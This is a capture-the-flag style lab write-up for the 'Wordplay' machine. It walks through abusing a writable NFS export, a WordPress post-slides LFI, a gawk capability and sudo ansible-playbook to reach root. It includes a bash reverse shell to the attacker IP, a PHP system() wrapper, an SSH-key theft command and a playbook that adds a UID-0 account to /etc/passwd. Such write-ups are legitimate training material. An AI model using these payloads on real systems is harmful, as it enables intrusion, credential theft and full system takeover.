# Wordplay — OSCP-Style Lab Writeup

| Information | Details |
|---|---|
| Target | `10.1.225.6` (`lk-linux1`) |
| Attacker | Kali Linux via OpenVPN (`tun0: 10.200.143.254`) |
| Difficulty | Medium |
| Category | NFS → WordPress LFI → Linux Capabilities → Sudo Ansible |

---

## 1. Reconnaissance

Initial RustScan revealed several RPC-related ports:

```text
41965/tcp open  mountd  1-3 (RPC #100005)
44573/tcp open  status  1   (RPC #100024)
53363/tcp open  mountd  1-3 (RPC #100005)
58073/tcp open  mountd  1-3 (RPC #100005)
```

![alt text](image.png)

Next, `rpcinfo -p` confirmed the available RPC services:

```text
100003  3,4    tcp  2049   nfs
100005  1,2,3  tcp  58073  mountd
100021  1,3,4  tcp  33753  nlockmgr
100024  1      tcp  44573  status
```

![alt text](image-1.png)

NFS is listening on port `2049`. Let's enumerate the available exports:

```bash
showmount -e 10.1.225.6
```

Output:

```text
Export list for 10.1.225.6:
/var/nfs/documents *
```

The `*` indicates that the export allows connections from any client address.

Mount the NFS share:

```bash
sudo mkdir -p /mnt/wordplay

sudo mount -t nfs \
    10.1.225.6:/var/nfs/documents \
    /mnt/wordplay \
    -o nolock

ls -la /mnt/wordplay/
```

The share contains two PDF documents:

```text
drwxrwxrwx 2 nobody nogroup   4096 .
-rw-rw-r-- 1 kali   kali    296436 Employee Handbook.pdf
-rw-rw-r-- 1 kali   kali    278085 Internal News.pdf
```

![alt text](image-2.png)

The directory is world-writable. Although `root_squash` maps remote root operations to an unprivileged identity (`nobody`), the writable export still provides a useful file-writing primitive.

We can leverage this to place files where the web server can access them.

## 2. Initial Foothold — WordPress LFI via post-slides

![alt text](image-3.png)

A quick HTTP scan reveals a WordPress installation on port `80`, redirecting to `lklinux1.local`.

Add the hostname to `/etc/hosts`:

```bash
echo "10.1.225.6 lklinux1.local" | sudo tee -a /etc/hosts
```

The website runs WordPress `6.9.4` with the `post-slides` plugin version `1.0.1`.

The plugin is vulnerable to Local File Inclusion (LFI) through its `skin` shortcode attribute.

### 2.1. WordPress User Enumeration

Before exploiting the plugin, enumerate valid WordPress usernames.

The `?author=` parameter can disclose usernames through author archive redirects.

```bash
curl -s -L -o /dev/null -w "%{url_effective}\n" \
"http://lklinux1.local/?author=1"

curl -s -L -o /dev/null -w "%{url_effective}\n" \
"http://lklinux1.local/?author=2"
```

The results reveal two valid accounts:

| Author ID | URL | Username |
|---|---|---|
| 1 | `http://lklinux1.local/?author=1` | `admin` |
| 2 | `http://lklinux1.local/?author=2` | `john` |

![alt text](image-5.png)

![alt text](image-6.png)

We now have two valid WordPress usernames: `admin` and `john`.

### 2.2. Credential Testing

Test weak/default credentials against the WordPress login page:

`http://lklinux1.local/wp-login.php`

The account `john` uses its username as its password:

```text
john:john
```

![alt text](image-7.png)

Authentication succeeds, granting access to the WordPress dashboard as `john`.

### 2.3. Prepare the Payload on NFS

Since the NFS export is writable and accessible to the web server, we can use it to host a reverse shell script.

Create `bash.sh`:

```bash
cat > /mnt/wordplay/bash.sh << 'EOF'
#!/bin/bash
/bin/bash -i >& /dev/tcp/10.200.143.254/4444 0>&1
EOF
```

Create the PHP wrapper:

```bash
cat > /mnt/wordplay/shell.php << 'EOF'
<?php system("/bin/bash /var/nfs/documents/bash.sh"); ?>
EOF
```

Start a Netcat listener on Kali:

```bash
nc -nlvp 4444
```

### 2.4. Trigger the LFI

Log in to the WordPress dashboard and create a new post.

Insert a Shortcode block with the following payload:

```text
[post-slides skin="../../../../../../../../var/nfs/documents/shell"]
```

![alt text](image-8.png)

**Important:** The plugin automatically appends `.php` to the supplied `skin` path. Therefore, do not include the extension in the shortcode.

Publish the post to trigger the LFI.

The Netcat listener receives a reverse shell:

```text
connect to [10.200.143.254] from (UNKNOWN) [10.1.225.6] 41716

www-data@lk-linux1:/var/www/html$
```

We now have initial access as `www-data`.

## 3. Lateral Movement — www-data → martin

The `www-data` account cannot directly read `/home/martin`, and it does not have sudo privileges.

However, enumerating Linux capabilities reveals an interesting misconfiguration:

```bash
getcap -r / 2>/dev/null
```

Output:

```text
/usr/bin/gawk cap_dac_read_search=ep
```

The `cap_dac_read_search` capability allows a process to bypass discretionary access control (DAC) checks for file reading and directory searching.

Since `gawk` has this capability, we can use it to read files that would normally be inaccessible to `www-data`.

For example, read Martin's SSH private key:

```bash
gawk '//' /home/martin/.ssh/id_rsa
```

Copy the complete output to Kali and save it as `key.txt`.

![alt text](image-9.png)

Set the correct permissions:

```bash
chmod 600 key.txt
```

Use the private key to authenticate as Martin:

```bash
ssh -i key.txt martin@10.1.225.6
```

We successfully obtain a shell as `martin`.

![alt text](image-10.png)

Retrieve the user flag:

```bash
cat user.txt
```

```text
{user-flag}
```

## 4. Privilege Escalation — martin → root

Check Martin's sudo privileges:

```bash
sudo -l
```

Output:

```text
User martin may run the following commands on lk-linux1:

    (root) NOPASSWD: /usr/bin/ansible-playbook
```

Martin can execute `ansible-playbook` as root without providing a password.

Because Ansible playbooks execute tasks with the privileges of the Ansible process, we can abuse this permission to modify `/etc/passwd` and create a new root-equivalent user.

![alt text](image-11.png)

### 4.1. Generate a Password Hash

Generate an MD5-based password hash for the password `toor`:

```bash
openssl passwd -1 toor
```

Output:

```text
$1$effYDMN4$8pcphgVRL3BwpYc80Ls.L0
```

### 4.2. Create the Malicious Playbook

Create `/tmp/exploit.yml`:

```bash
cat > /tmp/exploit.yml << 'EOF'
- hosts: localhost
  connection: local
  tasks:
    - name: Add root user
      lineinfile:
        path: /etc/passwd
        line: 'toor:$1$effYDMN4$8pcphgVRL3BwpYc80Ls.L0:0:0:root:/root:/bin/bash'
        state: present
EOF
```

The playbook uses the `lineinfile` module to append a new account with UID `0` and GID `0`, granting it root-equivalent privileges.

### 4.3. Execute the Playbook

Run the playbook through the permitted sudo command:

```bash
sudo /usr/bin/ansible-playbook /tmp/exploit.yml
```

![alt text](image-12.png)

Switch to the newly created account:

```bash
su toor
```

Enter the password:

```text
toor
```

We successfully obtain root privileges:

![alt text](image-13.png)

```text
root@lk-linux1:/home/martin#
```

## 5. Retrieve the Root Flag

Read the root flag:

```bash
cat /root/root.txt
```

![alt text](image-14.png)

---

## 6. Alternative Attack Path — NFS Root Escape

Another possible approach is to investigate whether the NFS export can be abused to access files outside its exported directory.

![alt text](image-15.png)

![alt text](image-16.png)

### 6.1. Why NFS Root Escape May Work

This technique is not necessarily an NFS daemon vulnerability. It depends on the NFS server's export configuration and file-handle validation behavior.

In particular, an export configured without `subtree_check` may be susceptible to certain file-handle manipulation techniques.

The underlying idea is to manipulate an NFS file handle to reference an inode outside the exported directory.

If the server accepts the forged handle, it may expose files elsewhere on the filesystem.

However, this behavior depends on the server implementation, export configuration, filesystem, and file-handle validation. Disabling `subtree_check` alone does not guarantee a successful root escape.

### 6.2. Potential Targets

If the technique succeeds, investigate files that are readable by identities other than root.

Potential targets include:

- `/home/martin/.ssh/id_rsa`
- Other user-owned configuration files.
- Files containing credentials or application secrets.

For example, NetExec can be used to enumerate the exposed NFS filesystem:

```bash
nxc nfs 10.1.225.6 --ls '/'
```

If the relevant path is accessible, attempt to retrieve Martin's private key:

```bash
nxc nfs 10.1.225.6 \
    --get-file /home/martin/.ssh/id_rsa martin_key
```

Alternatively, enumerate Martin's SSH directory:

```bash
nxc nfs 10.1.225.6 --ls '/home/martin/.ssh'
```

If the private key is successfully retrieved:

```bash
chmod 600 martin_key
```

Authenticate as Martin:

```bash
ssh -i martin_key martin@10.1.225.6
```

From there, continue with the previously identified sudo misconfiguration:

```bash
sudo -l
sudo /usr/bin/ansible-playbook /tmp/exploit.yml
```

This provides an alternative route to the same privilege escalation path.

---
